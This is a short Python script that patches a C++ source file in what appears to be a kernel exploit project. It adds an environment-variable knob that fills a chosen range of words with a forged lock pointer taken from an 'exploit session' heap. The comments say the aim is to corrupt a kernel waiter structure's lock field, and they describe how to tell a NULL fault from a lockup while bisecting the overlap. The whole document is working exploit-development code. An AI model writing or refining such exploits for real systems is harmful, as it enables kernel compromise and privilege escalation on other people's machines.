p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

old = nl.join([
    "                } else if (std::getenv(\"GLK_SIGRETURN_FILL_LOCK\") != nullptr) {",
    "                    /* every word = our lock: if the copy overlaps the waiter at all,",
    "                     * waiter->lock stops being NULL and the panic moves off address 0 */",
    "                    const uint64_t fill =",
    "                            static_cast<uint64_t>(session::g_exploit_session.heap.current.base) +",
    "                            0xE00ULL;",
    "                    for (size_t i = 0; i < 64; i++) stamp_words[i] = fill;",
    "                }",
])
assert old in s, "fill-lock branch not found"

new = nl.join([
    "                } else if (std::getenv(\"GLK_SIGRETURN_FILL_RANGE\") != nullptr) {",
    "                    /* Bisect: fill [lo, hi) with our lock and leave the rest zero.",
    "                     * A zero waiter->lock ends in a NULL fault inside",
    "                     * raw_spin_trylock(), which is clearly distinguishable from the",
    "                     * spin/lockup that appears once the copy really covers the lock",
    "                     * field. */",
    "                    const uint64_t fill =",
    "                            static_cast<uint64_t>(session::g_exploit_session.heap.current.base) +",
    "                            0xE00ULL;",
    "                    const char *range = std::getenv(\"GLK_SIGRETURN_FILL_RANGE\");",
    "                    unsigned long lo = 0, hi = 0;",
    "                    if (range != nullptr) (void) std::sscanf(range, \"%lx:%lx\", &lo, &hi);",
    "                    if (hi > 64) hi = 64;",
    "                    for (size_t i = lo; i < hi; i++) stamp_words[i] = fill;",
    "                    pr_info(\"sigreturn fill range %lu:%lu\\n\", lo, hi);",
    "                }",
])
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("bisect range knob added")
